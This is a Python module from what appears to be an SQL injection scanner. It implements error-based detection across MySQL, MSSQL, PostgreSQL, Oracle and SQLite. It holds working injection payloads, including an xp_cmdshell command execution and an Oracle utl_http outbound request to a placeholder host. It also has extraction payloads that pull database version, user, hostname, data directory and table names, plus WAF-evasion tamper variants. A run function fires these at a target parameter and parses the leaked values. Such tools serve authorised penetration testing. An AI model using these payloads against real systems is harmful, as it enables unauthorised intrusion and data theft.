"""
Technique: Error-Based SQLi Detection
---------------------------------------
Sends payloads that trigger DB errors and fingerprints
the DB engine from the error message.

Goes deep:
- Single quote, double quote, backtick
- Comment terminators
- Stacked queries
- Function-based errors (EXTRACTVALUE, UPDATEXML, etc.)
- Type confusion errors
- DB-specific error extractors
"""

from ..core import request, compare_responses, DB_ERROR_PATTERNS, R, G, Y, C, DIM, BOLD, RST
from ..tamper.engine import generate_variants
import re

# Core error-triggering payloads organized by technique
ERROR_PAYLOADS = [
    # Basic syntax breaks
    ("quote_single",       "'"),
    ("quote_double",       '"'),
    ("backtick",           "`"),
    ("quote_comment",      "'--"),
    ("quote_hash",         "'#"),
    ("quote_slash",        "'/*"),

    # Classic error payloads
    ("and_error",          "' AND 1=CONVERT(int,'a')--"),
    ("extractvalue",       "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--"),
    ("updatexml",          "' AND UPDATEXML(1,CONCAT(0x7e,VERSION()),1)--"),
    ("exp_overflow",       "' AND EXP(~(SELECT * FROM (SELECT VERSION())x))--"),
    ("double_error",       "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(VERSION(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"),

    # MSSQL specific
    ("mssql_convert",      "' CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--"),
    ("mssql_cast",         "'; SELECT CAST(@@version AS INT)--"),
    ("mssql_openrowset",   "' AND 1=1; EXEC master..xp_cmdshell 'ping -n 1 127.0.0.1'--"),

    # PostgreSQL specific
    ("pgsql_cast",         "' AND 1=CAST(version() AS INTEGER)--"),
    ("pgsql_div",          "' AND 1/(SELECT 0)=1--"),

    # Oracle specific
    ("oracle_rownum",      "' AND ROWNUM=1 AND 1=utl_http.request('http://x.x')--"),
    ("oracle_xmltype",     "' AND 1=xmltype('<?xml version=\"1.0\" encoding=\"UTF-8\"?>'||chr(60))--"),

    # Type juggling
    ("type_int",           "' AND 1=1.0e999--"),
    ("type_overflow",      "' AND 9999999999999999999999999999=1--"),

    # Stacked / subquery
    ("subquery_error",     "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"),
]

# DB-specific data extraction payloads (used after confirming error-based works)
EXTRACTION_PAYLOADS = {
    "MySQL": {
        "version":   "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT VERSION())))--",
        "database":  "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT DATABASE())))--",
        "user":      "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT USER())))--",
        "tables":    "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=DATABASE())))--",
        "hostname":  "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@hostname)))--",
        "datadir":   "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT @@datadir)))--",
    },
    "PostgreSQL": {
        "version":   "' AND 1=CAST(version() AS INTEGER)--",
        "database":  "' AND 1=CAST(current_database() AS INTEGER)--",
        "user":      "' AND 1=CAST(current_user AS INTEGER)--",
        "tables":    "' AND 1=CAST((SELECT string_agg(tablename,',') FROM pg_tables WHERE schemaname='public') AS INTEGER)--",
    },
    "MSSQL": {
        "version":   "'; SELECT CAST(@@VERSION AS INT)--",
        "database":  "'; SELECT CAST(DB_NAME() AS INT)--",
        "user":      "'; SELECT CAST(SYSTEM_USER AS INT)--",
        "tables":    "'; SELECT CAST((SELECT TOP 1 table_name FROM information_schema.tables) AS INT)--",
        "hostname":  "'; SELECT CAST(HOST_NAME() AS INT)--",
    },
    "Oracle": {
        "version":   "' AND 1=CAST((SELECT banner FROM v$version WHERE ROWNUM=1) AS NUMBER)--",
        "database":  "' AND 1=CAST((SELECT global_name FROM global_name) AS NUMBER)--",
        "user":      "' AND 1=CAST((SELECT user FROM dual) AS NUMBER)--",
        "tables":    "' AND 1=CAST((SELECT listagg(table_name,',') WITHIN GROUP (ORDER BY table_name) FROM all_tables) AS NUMBER)--",
    },
    "SQLite": {
        "version":   "' AND 1=CAST(sqlite_version() AS INTEGER)--",
        "tables":    "' AND 1=CAST((SELECT group_concat(tbl_name) FROM sqlite_master WHERE type='table') AS INTEGER)--",
    },
}


def extract_error_value(body: str) -> str:
    """
    Extract the actual data value from an error message.
    e.g. XPATH syntax error: '~5.7.32-log' → returns '5.7.32-log'
    """
    patterns = [
        r"XPATH syntax error: '~?([^']+)'",
        r"XPATH syntax error: '([^']+)'",
        r"Duplicate entry '([^']+)' for key",
        r"invalid input syntax for.*?: \"([^\"]+)\"",
        r"Conversion failed when converting.*?'([^']+)'",
        r"Cannot convert value '([^']+)'",
        r"invalid literal for int\(\) with base \d+: '([^']+)'",
        r"~([^\s<>\"']{3,})",
    ]
    for pat in patterns:
        m = re.search(pat, body, re.IGNORECASE)
        if m:
            return m.group(1).strip("~").strip()
    return None


def run(url: str, param: str, baseline: dict,
        method: str = "GET", cookies: str = None,
        waf_name: str = None, tamper: bool = False,
        verbose: bool = True) -> dict:
    """
    Run error-based detection on a single parameter.
    Returns finding dict or empty dict.
    """
    results = {
        "technique": "error_based",
        "vulnerable": False,
        "db_engine": None,
        "confirmed_by": [],
        "extracted_data": {},
        "payloads_tried": 0,
        "payloads_hit": [],
    }

    if verbose:
        print(f"\n  {C}[ERROR-BASED]{RST} Testing {len(ERROR_PAYLOADS)} payloads "
              f"on param: {Y}{param}{RST}")

    for name, payload in ERROR_PAYLOADS:
        # Generate tamper variants
        if tamper:
            variants = generate_variants(payload, waf_name)
        else:
            variants = [("raw", payload)]

        for variant_name, final_payload in variants:
            results["payloads_tried"] += 1

            if method.upper() == "GET":
                resp = request(url, params={param: final_payload}, cookies=cookies)
            else:
                resp = request(url, method=method,
                               data={param: final_payload}, cookies=cookies)

            diff = compare_responses(baseline, resp)

            # Check for DB errors
            if resp["detected_db"]:
                db = resp["detected_db"]
                results["vulnerable"] = True
                results["db_engine"] = db
                results["confirmed_by"].append({
                    "payload_name": name,
                    "variant": variant_name,
                    "payload": final_payload,
                    "db": db,
                    "error_patterns": resp["matched_errors"][:3],
                })
                results["payloads_hit"].append(name)

                if verbose:
                    print(f"\n  {R}{BOLD}[!!!] ERROR-BASED CONFIRMED{RST}")
                    print(f"        DB Engine : {R}{db}{RST}")
                    print(f"        Payload   : {final_payload[:80]}")
                    print(f"        Tamper    : {variant_name}")

                # Try to extract actual data
                if db in EXTRACTION_PAYLOADS:
                    if verbose:
                        print(f"\n  {C}[*] Extracting data via error messages...{RST}")

                    for data_type, ext_payload in EXTRACTION_PAYLOADS[db].items():
                        if tamper:
                            _, ext_final = generate_variants(ext_payload, waf_name)[1] if len(generate_variants(ext_payload, waf_name)) > 1 else (None, ext_payload)
                        else:
                            ext_final = ext_payload

                        if method.upper() == "GET":
                            ext_resp = request(url, params={param: ext_final}, cookies=cookies)
                        else:
                            ext_resp = request(url, method=method,
                                               data={param: ext_final}, cookies=cookies)

                        extracted = extract_error_value(ext_resp["body"])
                        if extracted:
                            results["extracted_data"][data_type] = extracted
                            if verbose:
                                print(f"  {G}[+] {data_type:<12}: {extracted}{RST}")

                return results  # found — stop testing more payloads

    if not results["vulnerable"] and verbose:
        print(f"  {DIM}[-] Error-based: not vulnerable{RST}")

    return results
